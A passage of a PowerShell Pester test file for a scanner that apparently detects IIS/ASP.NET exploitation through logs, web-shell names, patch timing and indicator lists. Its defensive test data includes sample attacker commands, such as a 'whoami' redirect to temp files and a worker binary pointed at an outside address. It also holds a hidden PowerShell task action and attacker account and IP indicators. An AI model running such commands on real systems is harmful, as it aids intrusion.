            @($f | Where-Object { $_.Check -eq 'IIS log: Attacker IP (IoC)' -and $_.Severity -eq 'Medium' }).Count | Should -Be 1
        }
        It 'counts one Medium row per pattern and lists the matched lines as Info samples' {
            $f = Invoke-Scan10 @($H10, (Line10 '192.0.2.10' '/search.aspx' 'q=HttpContext.Current'), (Line10 '192.0.2.11' '/search.aspx' 'q=HttpContext.Current'))
            $rows = @($f | Where-Object Check -eq 'IIS log: VB source in the URL')
            @($rows | Where-Object Severity -eq 'Medium').Count | Should -Be 1
            @($rows | Where-Object Severity -eq 'Info').Count | Should -Be 2
        }
        It 'says whether an address in the per-client summary is on the indicator list' {
            $f = Invoke-Scan10 @($H10, (Line10 '38.107.226.234' '/'), (Line10 '192.0.2.10' '/x/Windows/WinSxS/y/default.aspx' '-' '404'))
            $s = @($f | Where-Object Check -eq 'Attacker-IP / exploit requests in IIS logs')
            ($s | Where-Object { $_.Detail -match '^38\.107\.226\.234' }).Detail | Should -Match 'listed address'
            ($s | Where-Object { $_.Detail -match '^192\.0\.2\.10' }).Detail | Should -Match 'not a listed address'
        }
    }

    Context 'evidence the server wrote stays High' {
        It 'rates <Case> <Sev>' -ForEach @(
            @{ Case = 'a text file served to an ordinary client'; File = 'report.txt'; Ip = '192.0.2.10'; Sev = 'Medium' }
            @{ Case = 'an archive served to an ordinary client'; File = 'backup.zip'; Ip = '192.0.2.10'; Sev = 'Medium' }
            @{ Case = 'a text file served to an address that sent exploit requests'; File = 'report.txt'; Ip = '198.51.100.20'; Sev = 'Medium' }
            @{ Case = 'an archive served to an address that sent exploit requests'; File = 'backup.zip'; Ip = '198.51.100.20'; Sev = 'High' }
        ) {
            $staged = @([pscustomobject]@{ Name = $File; Extension = [IO.Path]::GetExtension($File) })
            # the download comes first in the log: the rating must not depend on the order of the lines
            $f = Invoke-Scan10 @($H10, (Line10 $Ip "/$File"), (Line10 '198.51.100.20' '/x/Windows/WinSxS/amd64_aspnet_webadmin/default.aspx' '-' '404')) $staged
            $d = @($f | Where-Object Check -eq 'Possible staged-file download')
            $d.Count | Should -Be 1
            $d[0].Severity | Should -Be $Sev
        }
        It 'rates the web shell name <Name> (new: <New>, shell code: <Code>) <Want>' -ForEach @(
            @{ Name = 'svc_status.aspx'; New = $false; Code = $false; Want = 'Medium' }
            @{ Name = 'svc_status.aspx'; New = $true; Code = $false; Want = 'Medium' }
            @{ Name = 'svc_status.aspx'; New = $false; Code = $true; Want = 'High' }
            @{ Name = 'w1a2b3c4d.aspx'; New = $true; Code = $false; Want = 'Medium' }
            @{ Name = 'nxw3b.aspx'; New = $false; Code = $false; Want = 'High' }
            @{ Name = 'inject_memshell.aspx'; New = $false; Code = $false; Want = 'High' }
            @{ Name = 'default.aspx'; New = $true; Code = $true; Want = $null }
        ) {
            Get-ShellNameSeverity $Name $New $Code | Should -Be $Want
        }
        It 'takes the evidence type of a correlated sequence from its highest member' {
            $t0 = [datetime]::new(2026, 12, 9, 10, 0, 0, [DateTimeKind]::Utc)
            function S10($Min, $Sev, $Type) { [pscustomobject]@{ TimestampUtc = $t0.AddMinutes($Min); ClientIp = '203.0.113.9'; SiteId = '1'; UriStem = '/a'; HttpStatus = '200'; SourceFile = 'u.log'; LineNumber = $Min; Patterns = @('p'); RuleIds = @(); Severity = $Sev; EvidenceType = $Type } }
            $script:Captured.Clear()
            Invoke-RequestCorrelation -Records @((S10 0 'Medium' 'ExploitationAttempt'), (S10 1 'High' 'PotentialDataExfiltration')) -WindowMinutes 15
            $c = @($Captured | Where-Object RuleId -eq 'NEM-CORR-001')
            $c[0].Severity | Should -Be 'High'
            $c[0].EvidenceType | Should -Be 'PotentialDataExfiltration'
            $script:Captured.Clear()
            Invoke-RequestCorrelation -Records @((S10 0 'Medium' 'ExploitationAttempt'), (S10 1 'Medium' 'ExploitationAttempt')) -WindowMinutes 15
            (@($Captured | Where-Object RuleId -eq 'NEM-CORR-001'))[0].EvidenceType | Should -Be 'ExploitationAttempt'
        }
    }

    Context 'client text that ASP.NET copies into an event' {
        It 'ignores a gadget name in <Case>' -ForEach @(
            @{ Case = 'the User-Agent of a 1316'; Msg = "Event code: 4009`r`nViewStateException information:`r`n    Exception message: Invalid viewstate. `r`n`tClient IP: 203.0.113.9`r`n`tPort: 5000`r`n`tReferer: `r`n`tPath: /default.aspx`r`n`tUser-Agent: TextFormattingRunProperties`r`n`tViewState: /wEy" }
            @{ Case = 'the Referer of a 1316'; Msg = "Event code: 4009`r`n    Exception message: Invalid viewstate. `r`n`tClient IP: 203.0.113.9`r`n`tPort: 5000`r`n`tReferer: http://x.example/ActivitySurrogateSelector`r`n`tPath: /a.aspx`r`n`tUser-Agent: curl`r`n`tViewState: x" }
            @{ Case = 'the Request URL of a 1309'; Msg = "Exception information:`r`n    Exception type: HttpException`r`n    Exception message: Not found`r`nRequest information:`r`n    Request URL: http://x.example/a.aspx?t=TextFormattingRunProperties`r`n    Request path: /a.aspx" }
        ) {
            Get-GadgetName $Msg | Should -BeNullOrEmpty
        }
    }

    Context 'patch state when an attempt arrived' {
        It 'is <Want> for <Case>' -ForEach @(
            @{ Case = 'a host that was not checked'; Known = $false; Exposed = $false; Inst = ''; From = ''; T = '2026-12-12 10:00'; Want = 'Unknown' }
            @{ Case = 'a server that is exposed now'; Known = $true; Exposed = $true; Inst = ''; From = ''; T = '2026-12-12 10:00'; Want = 'Unpatched' }
            @{ Case = 'a fix without an install date'; Known = $true; Exposed = $false; Inst = ''; From = ''; T = '2026-12-12 10:00'; Want = 'Unknown' }
            @{ Case = 'an attempt before the install day'; Known = $true; Exposed = $false; Inst = '2026-12-10'; From = '2026-12-11 08:00'; T = '2026-12-09 10:00'; Want = 'Unpatched' }
            @{ Case = 'an attempt after the fix became active'; Known = $true; Exposed = $false; Inst = '2026-12-10'; From = '2026-12-11 08:00'; T = '2026-12-12 10:00'; Want = 'Patched' }
            @{ Case = 'an attempt before the fix became active'; Known = $true; Exposed = $false; Inst = '2026-12-10'; From = '2026-12-11 08:00'; T = '2026-12-11 07:00'; Want = 'Unknown' }
            @{ Case = 'an attempt on the install day after the fix became active'; Known = $true; Exposed = $false; Inst = '2026-12-10'; From = '2026-12-10 21:16:16'; T = '2026-12-10 21:27:08'; Want = 'Patched' }
            @{ Case = 'a fix with no known time it became active'; Known = $true; Exposed = $false; Inst = '2026-12-10'; From = ''; T = '2026-12-12 10:00'; Want = 'Unknown' }
        ) {
            $p = [pscustomobject]@{ Known = $Known; Exposed = $Exposed; InstalledOn = $(if ($Inst) { [datetime]$Inst }); ActiveFrom = $(if ($From) { [datetime]$From }) }
            Get-PatchStateAt ([datetime]$T) $p | Should -Be $Want
        }
    }

    Context 'when the fix became active' {
        BeforeAll {
            function Fix10($Day) { [pscustomobject]@{ HotFixID = 'KB5137282'; InstalledOn = $(if ($Day) { [datetime]$Day }) } }
            function Ev10($State, $Time, $Kb = 'KB5137282') { [pscustomobject]@{ Kb = $Kb; State = $State; Time = [datetime]$Time } }
        }
        It 'is <Want> for <Case>' -ForEach @(
            # the lab: staged, two restarts, Installed written 8 s after the last start
            @{ Case = 'an install that a restart completed'; Fixes = @('2026-12-14'); Ev = @(@('Staged', '2026-12-14 20:52:51'), @('Installed', '2026-12-14 21:16:16')); Boot = '2026-12-14 21:16:08'; Want = '2026-12-14 21:16:16' }
            @{ Case = 'a restart after the install day'; Fixes = @('2026-12-10'); Ev = @(@('Staged', '2026-12-10 20:00'), @('Installed', '2026-12-10 21:00')); Boot = '2026-12-12 08:00'; Want = '2026-12-12 08:00' }
            @{ Case = 'an Installed time before the last start (clock off at start)'; Fixes = @('2026-12-14'); Ev = @(@('Staged', '2026-12-14 17:00'), @('Installed', '2026-12-14 18:00:08')); Boot = '2026-12-14 21:16:08'; Want = '2026-12-14 21:16:08' }
            @{ Case = 'a restart still pending'; Fixes = @(''); Ev = @(, @('Staged', '2026-12-14 14:24')); Boot = '2026-12-14 10:00'; Want = '' }
            @{ Case = 'an install with no start after it began'; Fixes = @('2026-12-14'); Ev = @(@('Staged', '2026-12-14 20:00'), @('Installed', '2026-12-14 21:00')); Boot = '2026-12-14 08:00'; Want = '' }
            @{ Case = 'an install without a Staged record and no start after it'; Fixes = @('2026-12-14'); Ev = @(, @('Installed', '2026-12-14 10:00')); Boot = '2026-12-14 08:00'; Want = '' }
            @{ Case = 'an install without a Staged record and a start after it'; Fixes = @('2026-12-14'); Ev = @(, @('Installed', '2026-12-14 10:00')); Boot = '2026-12-14 11:00'; Want = '2026-12-14 11:00' }
            @{ Case = 'only the install day and a start on a later day'; Fixes = @('2026-12-10'); Ev = @(); Boot = '2026-12-11 08:00'; Want = '2026-12-11 08:00' }
            @{ Case = 'only the install day and a start on that day'; Fixes = @('2026-12-10'); Ev = @(); Boot = '2026-12-10 18:00'; Want = '' }
            @{ Case = 'no fix in the installed-update list'; Fixes = @(); Ev = @(); Boot = '2026-12-10 18:00'; Want = '' }
        ) {
            $f = @($Fixes | ForEach-Object { Fix10 $_ })
            $e = @($Ev | ForEach-Object { Ev10 $_[0] $_[1] })
            $got = Get-FixActiveFrom $f $e ([datetime]$Boot)
            $(if ($got) { $got.ToString('yyyy-MM-dd HH:mm:ss') } else { '' }) | Should -Be $(if ($Want) { ([datetime]$Want).ToString('yyyy-MM-dd HH:mm:ss') } else { '' })
        }
        It 'takes the fix that became active last, and is unknown while one of them is not known' {
            $two = @((Fix10 '2026-12-10'), [pscustomobject]@{ HotFixID = 'KB5137283'; InstalledOn = [datetime]'2026-12-12' })
            $ev = @((Ev10 'Installed' '2026-12-10 09:00'), (Ev10 'Staged' '2026-12-12 09:00' 'KB5137283'), (Ev10 'Installed' '2026-12-12 10:00' 'KB5137283'))
            (Get-FixActiveFrom $two $ev ([datetime]'2026-12-12 09:59')).ToString('yyyy-MM-dd HH:mm') | Should -Be '2026-12-12 10:00'
            Get-FixActiveFrom $two $ev ([datetime]'2026-12-12 08:00') | Should -BeNullOrEmpty
        }
    }

    # Get-HotFix's InstalledOn is the UTC day: in the lab (Pacific time) an update installed at 23:10:26 on 14 December
    # showed 15 December. Each test names its time zone, so it gives the same result on any machine.
    Context 'install day without a time zone' {
        BeforeAll {
            $script:Pacific = [TimeZoneInfo]::FindSystemTimeZoneById('Pacific Standard Time')
            $script:Tokyo = [TimeZoneInfo]::FindSystemTimeZoneById('Tokyo Standard Time')
            function Utc($s) { [datetime]::SpecifyKind([datetime]$s, 'Utc') }
            function Fix15($Day) { [pscustomobject]@{ HotFixID = 'KB5137282'; InstalledOn = [datetime]$Day } }
        }
        It 'gives the local and the UTC day of a moment, earliest first' {
            (Get-DayPair (Utc '2026-12-15 07:13:34') $Pacific | ForEach-Object { $_.ToString('MM-dd') }) -join ',' | Should -Be '12-14,12-15'
            (Get-DayPair ([datetime]'2026-12-15 07:00') $Tokyo | ForEach-Object { $_.ToString('MM-dd') }) -join ',' | Should -Be '12-14,12-15'
            (Get-DayPair (Utc '2026-12-15 07:13:34') ([TimeZoneInfo]::Utc) | ForEach-Object { $_.ToString('MM-dd') }) -join ',' | Should -Be '12-15,12-15'
        }
        It 'does not call a fix installed after the last start when Windows wrote the next UTC day (Pacific, lab)' {
            @(Get-FixesAfterBoot @(Fix15 '2026-12-15') ([datetime]'2026-12-14 23:10:18') $Pacific).Count | Should -Be 0
        }
        It 'still calls a fix installed after the last start when its day is later on both readings' {
            @(Get-FixesAfterBoot @(Fix15 '2026-12-16') ([datetime]'2026-12-14 23:10:18') $Pacific).Count | Should -Be 1
        }
        It 'rates an attempt after the fix became active as Patched, on the install''s UTC day (Pacific, lab)' {
            $p = [pscustomobject]@{ Known = $true; Exposed = $false; InstalledOn = [datetime]'2026-12-15'; ActiveFrom = (Utc '2026-12-15 07:10:26') }
            Get-PatchStateAt (Utc '2026-12-15 07:13:34') $p $Pacific | Should -Be 'Patched'
            Get-PatchStateAt (Utc '2026-12-14 19:33:40') $p $Pacific | Should -Be 'Unpatched'
        }
        It 'does not count a start shortly before the install as the fix being active (Tokyo, no Setup record)' {
            # installed 08:00 on 15 December in Tokyo = 23:00 UTC on the 14th, so Windows writes the 14th; the start at 07:00
            # came before the install
            Get-FixActiveFrom @(Fix15 '2026-12-14') @() ([datetime]'2026-12-15 07:00') $Tokyo | Should -BeNullOrEmpty
            (Get-FixActiveFrom @(Fix15 '2026-12-14') @() ([datetime]'2026-12-16 07:00') $Tokyo).ToString('yyyy-MM-dd HH:mm') | Should -Be '2026-12-16 07:00'
        }
    }

    Context 'attempts that met patched code' {
        BeforeAll {
            $script:Fixed = [pscustomobject]@{ Known = $true; Exposed = $false; InstalledOn = [datetime]'2026-12-10'; ActiveFrom = [datetime]'2026-12-11 08:00' }
        }
        It 'gives the outcome state "<Want>" for <Case>' -ForEach @(
            @{ Case = 'no attempt'; Times = @(); Untimed = 0; Exposed = $false; Want = '' }
            @{ Case = 'attempts after the fix was active'; Times = @('2026-12-12 10:00', '2026-12-13 09:00'); Untimed = 0; Exposed = $false; Want = 'Patched' }
            @{ Case = 'a first attempt before the restart'; Times = @('2026-12-12 10:00', '2026-12-11 07:00'); Untimed = 0; Exposed = $false; Want = 'Unknown' }
            @{ Case = 'an attempt without a time'; Times = @('2026-12-12 10:00'); Untimed = 1; Exposed = $false; Want = 'Unknown' }
            @{ Case = 'only attempts without a time'; Times = @(); Untimed = 2; Exposed = $false; Want = 'Unknown' }
            @{ Case = 'a finding that says the fix may be off'; Times = @('2026-12-12 10:00'); Untimed = 0; Exposed = $true; Want = 'Exposed' }
        ) {
            "$(Get-AttemptOutcomeState @($Times | ForEach-Object { [datetime]$_ }) $Untimed $Fixed $Exposed)" | Should -Be $Want
        }
        It 'rates only the attempt rows Info, and keeps host evidence and the HTTP.sys rule' {
            $mk = { param($c, $s, $t, $r = '') [pscustomobject]@{ Check = $c; Severity = $s; EvidenceType = $t; RuleId = $r; Detail = 'd.' } }
            $down = @(
                (& $mk 'IIS log: VB source in the URL' 'Medium' 'ExploitationAttempt')
                (& $mk 'IIS rule NEM-HTTP-011: Implant control header sent by a client' 'Medium' 'ExploitationAttempt' 'NEM-HTTP-011')
                (& $mk 'Attacker-IP / exploit requests in IIS logs' 'Medium' 'ExploitationAttempt')
                (& $mk 'Related exploitation sequence' 'Medium' 'ExploitationAttempt' 'NEM-CORR-001')
                (& $mk 'ViewState verification failed (1316)' 'Medium' 'ExploitationAttempt' 'NEM-NET-001')
                (& $mk 'ASP.NET traversal error (1309)' 'Medium' 'ExploitationAttempt')
                (& $mk 'w3wp read WinSxS default.aspx (4663)' 'Medium' 'ExploitationAttempt')
                (& $mk 'Firewall log: attacker IP' 'Medium' 'ExploitationAttempt' 'NEM-NET-001'))
            $keep = @(
                (& $mk 'IIS rule NEM-HTTP-009: IIS2Bleed short-name 404 then 206 range read' 'Medium' 'ExploitationAttempt' 'NEM-HTTP-009')
                (& $mk 'IIS rule NEM-HTTP-010: HTTP status 888 (a scanner payload ran, Acronis TRU)' 'Medium' 'PotentialExecutionArtifact' 'NEM-HTTP-010')
                (& $mk 'Related exploitation sequence' 'High' 'PotentialDataExfiltration' 'NEM-CORR-001')
                (& $mk 'Carrier read, then compile (4663)' 'Medium' 'ExploitationAttempt' 'NEM-AUDIT-001')
                (& $mk 'Exploit breakout in a compiled page record' 'Medium' 'ExploitationAttempt' 'NEM-CACHE-001')
                (& $mk 'Firewall log: attacker IP' 'Medium' 'PostExploitationActivity' 'NEM-NET-001')
                (& $mk 'Connection to IoC IP (live)' 'Medium' 'PostExploitationActivity' 'NEM-NET-001')
                (& $mk 'Possible staged-file download' 'Medium' 'PotentialDataExfiltration'))
            # made like $Findings: @() on a New-Object list throws in Windows PowerShell 5.1 (a ::new() list does not)
            $rows = New-Object System.Collections.Generic.List[object]
            foreach ($r in $down + $keep) { $rows.Add($r) }
            Set-ProbeRowsInfo $rows | Should -Be $down.Count
            @($down | Where-Object Severity -ne 'Info').Count | Should -Be 0
            $down[0].Detail | Should -Match 'fix was active'
            @($keep | Where-Object Severity -eq 'Info').Count | Should -Be 0
        }
        It 'counts an attempt in a log without a date and time' {
            $script:UntimedAttempts = 0
            [void](Invoke-IisLogScan -Files @(New-Log10 @('#Fields: c-ip cs-uri-stem cs-uri-query sc-status', '38.107.226.234 /default.aspx - 200')) -Since ([datetime]'2026-12-01') -Staged @())
            $script:UntimedAttempts | Should -Be 1
        }
        It 'does not count a request that only an excluded rule flags' {
            $log = { New-Log10 @('#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status cs(X-Cmd)', '2026-12-10 12:00:00 192.0.2.70 /a.aspx - 200 whoami') }
            $script:LogAttempts = 0; $script:FirstAttemptUtc = $null
            [void](Invoke-IisLogScan -Files @(& $log) -Since ([datetime]'2026-12-01') -Staged @())
            $script:LogAttempts | Should -Be 1   # the line is an attempt when the rule is on
            $script:ExcludedRules['NEM-HTTP-011'] = @{ High = 0; Medium = 0; Info = 0 }
            try {
                $script:LogAttempts = 0; $script:FirstAttemptUtc = $null
                [void](Invoke-IisLogScan -Files @(& $log) -Since ([datetime]'2026-12-01') -Staged @())
                $script:LogAttempts | Should -Be 0
                $script:FirstAttemptUtc | Should -BeNullOrEmpty
            } finally { $script:ExcludedRules.Remove('NEM-HTTP-011') }
        }
    }

    Context 'unknown is not clean' {
        It 'rates an event log that starts after the window start Incomplete, a gap even for an optional source' {
            $s = Get-EventLogState ([datetime]'2026-12-14 11:56:57') $true ([datetime]'2026-12-08')
            $s.State | Should -Be 'Incomplete'
            $s.Detail | Should -Match '2026-12-14 11:56'
            Test-CoverageGap 'Incomplete' $true | Should -BeTrue
            (Get-EventLogState ([datetime]'2026-12-01') $true ([datetime]'2026-12-08')).State | Should -Be 'Successfully inspected'
            (Get-EventLogState ([datetime]'2026-12-14') $false ([datetime]'2026-12-08')).State | Should -Be 'Incomplete'   # nothing found in a log that misses days is not clean
            (Get-EventLogState ([datetime]'2026-12-01') $false ([datetime]'2026-12-08')).State | Should -Be 'No relevant events'
            (Get-EventLogState $null $false ([datetime]'2026-12-08')).State | Should -Be 'No relevant events'
        }
        It 'reports a log folder that starts more than a day after the window start and has no older file' {
            $since = [datetime]::new(2026, 12, 8, 0, 0, 0, [DateTimeKind]::Utc)
            $rows = @(Get-IisRetentionGaps @(
                    [pscustomobject]@{ Folder = 'C:\logs\W3SVC1'; Oldest = '2026-12-14 19:33:40'; HasOlderFile = $false }
                    [pscustomobject]@{ Folder = 'C:\logs\W3SVC2'; Oldest = '2026-12-14 19:33:40'; HasOlderFile = $true }
                    [pscustomobject]@{ Folder = 'C:\logs\W3SVC3'; Oldest = '2026-12-08 05:00:00'; HasOlderFile = $false }
                ) $since)
            $rows.Count | Should -Be 1
            $rows[0] | Should -Match 'W3SVC1.*2026-12-14 19:33:40'
        }
        It 'counts the records in the window per file and keeps the oldest record of any time' {
            $script:LogFileStats.Clear()
            $file = New-Log10 @($H10, '2026-11-20 10:00:00 10.0.0.5 GET / - 443 192.0.2.10 x - 200 5', (Line10 '192.0.2.10' '/a'), '2026-12-10 08:00:00 10.0.0.5 GET /b - 443 192.0.2.10 x - 200 5')
            [void](Invoke-IisLogScan -Files @($file) -Since ([datetime]'2026-12-01') -Staged @())
            $s = $LogFileStats[$file.FullName]
            $s.Records | Should -Be 2
            $s.Oldest | Should -Be '2026-11-20 10:00:00'
            $s.First | Should -Be '2026-12-09 10:00:01'
            $s.Last | Should -Be '2026-12-10 08:00:00'
        }
        It 'reports a log file without a #Fields line as not read' {
            $before = $LogReadIssues.Count
            [void](Invoke-IisLogScan -Files @(New-Log10 @('2026-12-09 10:00:01 192.0.2.10 GET / - 200')) -Since ([datetime]'2026-12-01') -Staged @())
            $LogReadIssues.Count | Should -Be ($before + 1)
            $LogReadIssues[-1] | Should -Match '#Fields'
        }
        It 'records a log that lacks the client address or URL fields' {
            $script:LogFieldIssues.Clear()
            [void](Invoke-IisLogScan -Files @(New-Log10 @('#Fields: date time cs-method sc-status', '2026-12-09 10:00:01 GET 200')) -Since ([datetime]'2026-12-01') -Staged @())
            $LogFieldIssues.Count | Should -Be 1
            $LogFieldIssues[0] | Should -Match 'c-ip'
        }
        It 'sets attemptsOnly only when every High and Medium finding is an attempt' {
            $a = [pscustomobject]@{ Check = 'IIS log: VB source in the URL'; Severity = 'Medium'; EvidenceType = 'ExploitationAttempt' }
            $p = [pscustomobject]@{ Check = 'New service (7045)'; Severity = 'Medium'; EvidenceType = 'Persistence' }
            $x = [pscustomobject]@{ Check = 'Patch'; Severity = 'High'; EvidenceType = 'Exposure' }
            Test-AttemptsOnly @($a, $x) | Should -BeTrue
            Test-AttemptsOnly @($a, $p) | Should -BeFalse
            Test-AttemptsOnly @($x) | Should -BeFalse
            Test-AttemptsOnly @() | Should -BeFalse
        }
        It 'writes the attempt fields into the summary line' {
            $run = New-RunInfo -Version '2.10.0' -RunId 'r' -Start ([datetime]'2026-12-14') -End ([datetime]'2026-12-14') -Since ([datetime]'2026-12-08') -CatalogueAsOf '2026-12-14'
            $c = [pscustomobject]@{ High = 0; Medium = 2; Exposure = 0 }
            $s = Get-RunSummary -Counts $c -Gaps @() -Partial $false -Excluded @() -Run $run -Report 'r.csv' -Attempts 3 -AttemptsOnly $true -OutcomeUnknown $true -Mode 'logsOnly'
            ConvertTo-SummaryLine $s | Should -Match '"partial":false,"attempts":3,"attemptsOnly":true,"outcomeUnknown":true,"mode":"logsOnly",'
        }
    }

    Context 'Windows Firewall log (format checked on Windows Server 2025)' {
        It 'rates listed addresses by direction, within the window, in local time' {
            $p = Join-Path $TestDrive 'pfirewall.log'
            [IO.File]::WriteAllLines($p, [string[]]@('#Version: 1.5', '#Software: Microsoft Windows Firewall', '#Time Format: Local',
                    '#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid',
                    '2026-12-10 10:00:00 ALLOW TCP 38.107.226.234 10.0.0.5 50000 80 0 - 0 0 0 - - - RECEIVE 4',
                    '2026-12-10 10:01:00 DROP TCP 10.0.0.5 149.104.111.71 50001 443 0 - 0 0 0 - - - SEND 1234',
                    '2026-12-01 10:01:00 ALLOW TCP 10.0.0.5 149.104.111.71 50002 443 0 - 0 0 0 - - - SEND 1234',
                    '2026-12-10 10:02:00 ALLOW TCP 10.0.0.5 34.101.232.26 50003 443 0 - 0 0 0 - - - SEND 1234',
                    '2026-12-10 10:03:00 ALLOW TCP 10.0.0.5 192.0.2.10 50004 443 0 - 0 0 0 - - - SEND 1234'))
            $h = @(Get-FirewallIocHits $p ([datetime]'2026-12-08'))
            $h.Count | Should -Be 3
            ($h | Where-Object Remote -eq '38.107.226.234').Severity | Should -Be 'Medium'
            ($h | Where-Object Remote -eq '149.104.111.71').Severity | Should -Be 'High'
            ($h | Where-Object Remote -eq '34.101.232.26').Severity | Should -Be 'Medium'
        }
        It 'rates a line without a direction column Medium' {
            $p = Join-Path $TestDrive 'pfirewall-old.log'
            [IO.File]::WriteAllLines($p, [string[]]@('#Fields: date time action protocol src-ip dst-ip src-port dst-port', '2026-12-10 10:01:00 ALLOW TCP 10.0.0.5 149.104.111.71 50001 443'))
            (@(Get-FirewallIocHits $p ([datetime]'2026-12-08')))[0].Severity | Should -Be 'Medium'
        }
    }
}

Describe 'Indicators of 13 and 14 December 2026' {
    It 'flags the marker or name in a command line or script block: <Text>' -ForEach @(
        @{ Text = 'cmd /c whoami > %TEMP%\kh_of3a9c 2> %TEMP%\kh_ef3a9c & echo KH-END >> %TEMP%\kh_of3a9c' }   # Field Effect
        @{ Text = '$m = New-Object Threading.Mutex($false, ''NEMGUARD-1d21e53426b9'')' }   # HoneyLabs, Lupovis
        @{ Text = 'Write-Output NEMGUARD-HEARTBEAT' }
        @{ Text = 'C:\inetpub\ASPNET_Cache\iisexpress_worker.exe -o 203.0.113.5:443' }   # Unit 42
    ) {
        Test-CmdIoc $Text | Should -BeTrue
    }
    It 'does not flag <Text>' -ForEach @(
        @{ Text = '"C:\Program Files\IIS Express\iisexpress.exe" /site:WebApp' }
        @{ Text = 'notepad.exe C:\notes\khend.txt' }
    ) {
        Test-CmdIoc $Text | Should -BeFalse
    }
    It 'names the output file <Name> as a suspicious temp file: <Hit>' -ForEach @(
        @{ Name = 'kh_of3a9c'; Hit = $true }
        @{ Name = 'kh_ef3a9c'; Hit = $true }
        @{ Name = 'kh_of'; Hit = $false }
        @{ Name = 'khof3a9c'; Hit = $false }
    ) {
        $Name -match $TempNameRegex | Should -Be $Hit
    }
    It 'recognises a file Weaxor renamed to .rox: <Name> is <Hit>' -ForEach @(
        @{ Name = 'orders.mdf.rox'; Hit = $true }
        @{ Name = 'bootmgr.rox'; Hit = $true }
        @{ Name = 'project.roxio'; Hit = $false }
        @{ Name = 'notes.rox.txt'; Hit = $false }
    ) {
        $Name -match $RansomExtRx | Should -Be $Hit
    }
    It 'finds the completion marker in both spellings: <Text>' -ForEach @(
        @{ Text = 'dir 1> nem_1a2b3c4d.txt & echo NEMESIISEND9F3A'; Want = 'NEMESIISEND' }   # Sophos X-Ops
        @{ Text = 'echo NEMESISEND1A2B'; Want = 'NEMESISEND' }   # a community pack's spelling
    ) {
        Test-CommunityMarkerBytes ([Text.Encoding]::ASCII.GetBytes($Text)) | Should -Be $Want
    }
    It 'rates a running child of w3wp.exe: <Name> is <Sev>' -ForEach @(
        @{ Name = 'cmd.exe'; Cl = 'cmd.exe /c whoami'; Sev = 'High' }
        @{ Name = 'notepad.exe'; Cl = 'C:\Windows\system32\notepad.exe'; Sev = 'High' }   # Sophos: an injected stager; ThreatDown: it started the encryptor
        @{ Name = 'csc.exe'; Cl = 'csc.exe /noconfig @x.cmdline'; Sev = 'Info' }
    ) {
        Get-RunningWebChildSeverity $Name $Cl | Should -Be $Sev
    }
    It 'knows the attacker account <Name>: <Hit>' -ForEach @(
        @{ Name = 'svc_iis'; Hit = $true }
        @{ Name = 'svc_iis2'; Hit = $true }
        @{ Name = 'nmsadm'; Hit = $true }   # Unit 42
        @{ Name = 'nmsadmin'; Hit = $false }
        @{ Name = 'svc32'; Hit = $true }   # Bitdefender, WithSecure
        @{ Name = 'svc321'; Hit = $false }
        @{ Name = 'Administrator'; Hit = $false }
    ) {
        $Name -match $AttackerAccountRx | Should -Be $Hit
    }
    It 'finds a carrier page renamed to defauIt.aspx in a WinSxS folder' {
        $sxs = Join-Path $TestDrive 'WinSxS'
        foreach ($d in 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_x', 'wow64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_y', 'amd64_microsoft-windows-notepad_31bf_10.0.1_none_z') { New-Item -ItemType Directory -Force -Path (Join-Path $sxs $d) | Out-Null }
        Set-Content -LiteralPath (Join-Path $sxs 'amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_x\defauIt.aspx') -Value 'x'
        Set-Content -LiteralPath (Join-Path $sxs 'wow64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_y\default.aspx') -Value 'x'
        Set-Content -LiteralPath (Join-Path $sxs 'amd64_microsoft-windows-notepad_31bf_10.0.1_none_z\defauIt.aspx') -Value 'x'
        $hit = @(Get-CarrierLockout $sxs)
        $hit.Count | Should -Be 1
        $hit[0] | Should -BeLike '*aspnet_webadmin*_x\defauIt.aspx'
    }
}

Describe 'Host signs from first-hand reports read on 15 December 2026' {
    It 'rates the task <Name> as <Sev>' -ForEach @(
        @{ Name = '\MyTaska'; Sev = 'Medium' }              # WithSecure
        @{ Name = '\WHDL_ps_wget'; Sev = 'Medium' }         # WithSecure
        @{ Name = '\WinSvcCacheUpdate'; Sev = 'Medium' }    # Zscaler
        @{ Name = '\IISCacheMaintenance'; Sev = 'Medium' }  # Wiz
        @{ Name = '\UpdateIntegrity'; Sev = 'Medium' }      # Huntress update 9, possible Pikabot
    ) {
        Get-IocTaskSeverity $Name | Should -Be $Sev
    }
    It 'does not take the task name <Name> for one of them' -ForEach @(
        @{ Name = '\MyTask' }
        @{ Name = '\Vendor\UpdateIntegrityCheck' }
        @{ Name = '\Backup\IISCacheMaintenanceWeekly' }
    ) {
        Get-IocTaskSeverity $Name | Should -BeNullOrEmpty
    }
    It 'reports an Edge update task that does not start the Edge updater: <Name>, <Action>' -ForEach @(
        @{ Name = 'MicrosoftEdgeUpdateTaskMachineCore'; Action = 'C:\Users\Public\x.exe'; Want = $true }
        @{ Name = 'MicrosoftEdgeUpdateTaskMachineUA'; Action = 'powershell.exe -w hidden'; Want = $true }
        @{ Name = 'MicrosoftEdgeUpdateTaskMachineCore{6F3A1C2B-1111-2222-3333-444455556666}'; Action = 'C:\Windows\Temp\a.exe'; Want = $true }
        @{ Name = 'MicrosoftEdgeUpdateTaskMachineCore'; Action = 'C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe /c'; Want = $false }
        @{ Name = 'MicrosoftEdgeUpdateTaskMachineUA{6F3A1C2B-1111-2222-3333-444455556666}'; Action = '"%ProgramFiles(x86)%\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /ua /installsource scheduler'; Want = $false }
        @{ Name = 'MicrosoftEdgeUpdateTaskMachineCore'; Action = ''; Want = $false }
        @{ Name = 'GoogleUpdateTaskMachineCore'; Action = 'C:\Windows\Temp\a.exe'; Want = $false }
    ) {
        Test-FakeEdgeTask $Name $Action | Should -Be $Want
    }
    It 'rates the Temp file <Name>: <Hit>' -ForEach @(
        @{ Name = 'CSFalconService.exe'; Hit = $true }   # Wiz: a fake name of CrowdStrike's sensor
        @{ Name = 'n12345678.txt'; Hit = $true }         # eSentire
        @{ Name = 'n1234567.txt'; Hit = $true }
